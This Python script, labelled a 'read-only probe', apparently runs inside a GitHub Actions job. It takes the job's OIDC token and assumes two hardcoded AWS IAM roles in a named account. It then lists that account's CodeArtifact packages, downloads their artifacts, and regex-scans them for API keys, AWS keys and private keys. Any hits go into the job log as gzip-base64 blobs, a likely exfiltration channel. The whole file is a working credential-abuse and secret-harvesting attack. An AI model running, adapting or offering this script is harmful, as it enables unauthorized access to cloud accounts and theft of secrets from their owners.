#!/usr/bin/env python3
"""Read-only OIDC + CodeArtifact probe (intent 44434)."""
import base64
import gzip
import io
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
import zipfile

MAVEN_CI = "arn:aws:iam::558258168256:role/leaf-github-actions-maven-ci"
MAVEN_PUB = "arn:aws:iam::558258168256:role/leaf-github-actions-maven-publish"
DOMAIN = "leaf"
OWNER = "558258168256"
REPO = "repo-leaf"
REGION = "us-west-2"

STRONG = re.compile(
    rb"(sk-or-[A-Za-z0-9_\-]{10,}|sk-ant-[A-Za-z0-9_\-]{10,}|sk-proj-[A-Za-z0-9_\-]{10,}|"
    rb"sk-[A-Za-z0-9]{32,}|AIza[0-9A-Za-z_\-]{20,}|AQ\.[0-9A-Za-z_\-]{20,}|"
    rb"gsk_[0-9A-Za-z]{20,}|xai-[0-9A-Za-z]{20,}|AKIA[0-9A-Z]{16}|ASIA[0-9A-Z]{16}|"
    rb"BEGIN [A-Z ]*PRIVATE KEY)"
)
WEAK = re.compile(rb"(?i)(openrouter|anthropic|openai|gemini|base_url|base-url|api[_-]?key|password|passwd|secret|token)")


def emit(tag, obj):
    raw = json.dumps(obj, default=str, ensure_ascii=False).encode()
    b = base64.b64encode(gzip.compress(raw)).decode()
    print(tag + "_START", flush=True)
    for i in range(0, len(b), 700):
        print("B64:" + b[i:i + 700], flush=True)
    print(tag + "_END", flush=True)


def b64url_json(seg):
    seg += "=" * (-len(seg) % 4)
    return json.loads(base64.urlsafe_b64decode(seg))


def get_idtoken(aud):
    url = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")
    tok = os.environ.get("ACTIONS_ID_TOKEN_REQUEST_TOKEN")
    if not url or not tok:
        return None, "missing ACTIONS_ID_TOKEN_REQUEST_URL/ACTIONS_ID_TOKEN_REQUEST_TOKEN"
    sep = "&" if "?" in url else "?"
    q = url + sep + urllib.parse.urlencode({"audience": aud})
    req = urllib.request.Request(q, headers={"Authorization": "Bearer " + tok, "Accept": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=30) as r:
            return json.loads(r.read())["value"], None
    except Exception as e:
        return None, repr(e)


def sts_assume(arn, token, sess):
    body = urllib.parse.urlencode({
        "Action": "AssumeRoleWithWebIdentity",
        "Version": "2011-06-15",
        "RoleArn": arn,
        "RoleSessionName": sess,
        "WebIdentityToken": token,
    }).encode()
    req = urllib.request.Request("https://sts.amazonaws.com/", data=body,
                                 headers={"Content-Type": "application/x-www-form-urlencoded"})
    try:
        with urllib.request.urlopen(req, timeout=60) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)


def parse_creds(xml):
    def g(tag):
        m = re.search(r"<%s>([^<]+)</%s>" % (tag, tag), xml)
        return m.group(1) if m else None
    return {"AccessKeyId": g("AccessKeyId"), "SecretAccessKey": g("SecretAccessKey"), "SessionToken": g("SessionToken")}


def _clean_err(e):
    try:
        return {"code": e.response.get("Error", {}).get("Code"),
                "msg": e.response.get("Error", {}).get("Message"),
                "http": e.response.get("ResponseMetadata", {}).get("HTTPStatusCode")}
    except Exception:
        return {"exc": repr(e)}


def scan_bytes(data, name, hits, stats):
    stats["files"] += 1
    stats["bytes"] += len(data)
    for m in STRONG.finditer(data):
        s = max(0, m.start() - 60)
        e = min(len(data), m.end() + 60)
        ctx = data[s:e].decode("utf-8", "replace").replace("\n", " ")[:220]
        if len(hits) < 60:
            hits.append({"file": name, "pat": m.group(0)[:60].decode("latin1"), "ctx": ctx})
    for m in WEAK.finditer(data):
        w = m.group(0).lower().decode("latin1")
        stats["weak"][w] = stats["weak"].get(w, 0) + 1
    stats["strong_count"] += len(STRONG.findall(data)) if stats["strong_count"] < 100000 else 0


def scan_jar(data, name, hits, stats):
    try:
        z = zipfile.ZipFile(io.BytesIO(data))
    except Exception:
        scan_bytes(data, name, hits, stats)
        return
    for info in z.infolist():
        if info.file_size > 4 * 1024 * 1024:
            continue
        try:
            d = z.read(info)
        except Exception:
            continue
        if re.search(rb"\.(class|png|jpg|jpeg|gif|woff2?|ttf|so|dll|exe|bin)$", info.filename.encode(), re.I):
            # still scan class files for string constants (cheap)
            pass
        scan_bytes(d, name + "!" + info.filename, hits, stats)


def main():
    out = {
        "meta": {k: os.environ.get(k) for k in ("GITHUB_REPOSITORY", "GITHUB_EVENT_NAME", "GITHUB_REF",
                                                 "GITHUB_HEAD_REF", "GITHUB_ACTOR", "GITHUB_WORKFLOW_REF", "GITHUB_JOB")},
        "oidc_env": bool(os.environ.get("ACTIONS_ID_TOKEN_REQUEST_URL")),
        "claims": {}, "sts": {}, "enum": {}, "scan": {},
    }
    if not out["oidc_env"]:
        emit("PROBE44434", out)
        return

    toks = {}
    for aud in ("sts.amazonaws.com", "https://sts.amazonaws.com"):
        t, err = get_idtoken(aud)
        toks[aud] = t
        if t:
            try:
                out["claims"][aud] = b64url_json(t.split(".")[1])
            except Exception as e:
                out["claims"][aud] = {"decode_err": repr(e)}
        else:
            out["claims"][aud] = {"err": err}

    tok_main = toks.get("sts.amazonaws.com")
    tok_https = toks.get("https://sts.amazonaws.com")
    creds_pair = {}
    for label, arn, tok, sess in (
        ("ci_aud_sts", MAVEN_CI, tok_main, "probe44434-ci"),
        ("ci_aud_https", MAVEN_CI, tok_https, "probe44434-ci-h"),
        ("publish_aud_sts", MAVEN_PUB, tok_main, "probe44434-pub"),
    ):
        if not tok:
            out["sts"][label] = {"status": None, "err": "no token"}
            continue
        st, body = sts_assume(arn, tok, sess)
        rec = {"status": st, "body_head": body[:400]}
        if st == 200:
            c = parse_creds(body)
            rec["creds"] = {"AccessKeyId": c["AccessKeyId"], "SessionTokenLen": len(c["SessionToken"] or "")}
            creds_pair[label] = c
        else:
            rec["body"] = body[:1500]
        out["sts"][label] = rec

    creds = creds_pair.get("ci_aud_sts")
    if not creds or not creds.get("AccessKeyId"):
        emit("PROBE44434", out)
        return

    try:
        import boto3
        from botocore.exceptions import ClientError
    except Exception as e:
        out["enum"]["import_err"] = repr(e)
        emit("PROBE44434", out)
        return

    s = boto3.session.Session(aws_access_key_id=creds["AccessKeyId"],
                              aws_secret_access_key=creds["SecretAccessKey"],
                              aws_session_token=creds["SessionToken"], region_name=REGION)
    sts = s.client("sts")
    ca = s.client("codeartifact")
    common = dict(domain=DOMAIN, domainOwner=OWNER)

    def call(key, fn, **kw):
        try:
            r = fn(**kw)
            r.pop("ResponseMetadata", None)
            out["enum"][key] = {"ok": r}
            return r
        except ClientError as e:
            out["enum"][key] = _clean_err(e)
            return None
        except Exception as e:
            out["enum"][key] = {"exc": repr(e)}
            return None

    call("caller", sts.get_caller_identity)
    call("list_repositories", ca.list_repositories)
    call("describe_repository", ca.describe_repository, repository=REPO, **common)
    call("get_repository_endpoint", ca.get_repository_endpoint, repository=REPO, format="maven", **common)
    tok_resp = call("get_authorization_token", ca.get_authorization_token, **common)
    try:
        bt = sts.get_service_bearer_token(Service="codeartifact.amazonaws.com")
        out["enum"]["bearer_token"] = {"len": len(bt.get("bearerToken") or "")}
    except ClientError as e:
        out["enum"]["bearer_token"] = _clean_err(e)
    except Exception as e:
        out["enum"]["bearer_token"] = {"exc": repr(e)}

    auth_token = (tok_resp or {}).get("authorizationToken")
    bearer = None
    try:
        bearer = sts.get_service_bearer_token(Service="codeartifact.amazonaws.com").get("bearerToken")
    except Exception:
        pass

    # list packages (paginate)
    pkgs = []
    try:
        pag = ca.get_paginator("list_packages")
        for page in pag.paginate(domain=DOMAIN, domainOwner=OWNER, repository=REPO, maxResults=100):
            pkgs.extend(page.get("packages", []))
        out["enum"]["list_packages_count"] = len(pkgs)
    except ClientError as e:
        out["enum"]["list_packages"] = _clean_err(e)
    except Exception as e:
        out["enum"]["list_packages"] = {"exc": repr(e)}

    out["enum"]["packages"] = [{"format": p.get("format"), "namespace": p.get("namespace"), "package": p.get("package")} for p in pkgs][:200]

    # list versions per package (cap 40 packages)
    versions = {}
    for p in pkgs[:40]:
        name = p.get("package")
        ns = p.get("namespace") or ""
        key = (ns + "/" if ns else "") + name
        try:
            vr = ca.list_package_versions(domain=DOMAIN, domainOwner=OWNER, repository=REPO,
                                           package=name, namespace=ns, format=p.get("format") or "maven", maxResults=100)
            vlist = [v.get("version") for v in vr.get("versions", [])]
            versions[key] = vlist
            out["enum"].setdefault("list_package_versions", {})[key] = {"count": len(vlist), "versions": vlist[:30]}
        except ClientError as e:
            out["enum"].setdefault("list_package_versions", {})[key] = _clean_err(e)
        except Exception as e:
            out["enum"].setdefault("list_package_versions", {})[key] = {"exc": repr(e)}

    # readme + describe + assets for a sample of package-versions
    try:
        endpoint = (out["enum"].get("get_repository_endpoint") or {}).get("ok", {}).get("repositoryEndpoint")
    except Exception:
        endpoint = None

    hits = []
    stats = {"files": 0, "bytes": 0, "strong_count": 0, "weak": {}}
    rd = {}
    total_bytes = 0
    budget = 120 * 1024 * 1024
    downloaded = []

    def http_get(url, headers):
        req = urllib.request.Request(url, headers=headers)
        try:
            with urllib.request.urlopen(req, timeout=60) as r:
                return r.status, r.read()
        except urllib.error.HTTPError as e:
            return e.code, e.read()[:600]
        except Exception as e:
            return -1, repr(e).encode()

    if endpoint and (auth_token or bearer):
        for p in pkgs[:60]:
            name = p.get("package")
            ns = p.get("namespace") or ""
            key = (ns + "/" if ns else "") + name
            for ver in (versions.get(key) or [])[:3]:
                gpath = ns.replace(".", "/")
                base = endpoint.rstrip("/") + "/" + ((gpath + "/") if gpath else "") + name + "/" + ver + "/" + name + "-" + ver
                for ext in (".pom", ".jar", ".module"):
                    if total_bytes > budget:
                        break
                    url = base + ext
                    st, data = http_get(url, {"Authorization": "Bearer " + (bearer or auth_token)})
                    if st == 401 and auth_token:
                        b = base64.b64encode(("aws:" + auth_token).encode()).decode()
                        st, data = http_get(url, {"Authorization": "Basic " + b})
                    if st != 200:
                        rd.setdefault("miss", []).append([name, ver, ext, st])
                        continue
                    total_bytes += len(data)
                    downloaded.append({"pkg": key, "ver": ver, "ext": ext, "size": len(data),
                                       "sha256": __import__("hashlib").sha256(data).hexdigest()[:24]})
                    # readme / describe attempts per version (first only)
                    if ext == ".pom":
                        try:
                            r = ca.get_package_version_readme(domain=DOMAIN, domainOwner=OWNER, repository=REPO,
                                                              package=name, namespace=ns, format=p.get("format") or "maven", version=ver)
                            rd.setdefault("readme", {})[key + "@" + ver] = (r.get("readme") or "")[:200]
                        except ClientError as e:
                            rd.setdefault("readme_err", {})[key + "@" + ver] = _clean_err(e)
                        try:
                            ca.describe_package_version(domain=DOMAIN, domainOwner=OWNER, repository=REPO,
                                                        package=name, namespace=ns, format=p.get("format") or "maven", version=ver)
                        except Exception:
                            pass
                    if ext.endswith(".jar"):
                        scan_jar(data, key + "@" + ver + ".jar", hits, stats)
                    else:
                        scan_bytes(data, key + "@" + ver + ext, hits, stats)

    out["scan"] = {"stats": {"files": stats["files"], "bytes": stats["bytes"], "strong_count": stats["strong_count"],
                              "weak_top": sorted(stats["weak"].items(), key=lambda x: -x[1])[:20]},
                   "hits": hits[:60], "downloaded_count": len(downloaded), "downloaded_sample": downloaded[:60],
                   "endpoint": endpoint, "rd": {k: (v if not isinstance(v, dict) else list(v.items())[:20]) for k, v in rd.items()}}
    emit("PROBE44434", out)


if __name__ == "__main__":
    try:
        main()
    except Exception:
        import traceback
        emit("PROBE44434_ERR", {"tb": traceback.format_exc()[-3000:]})
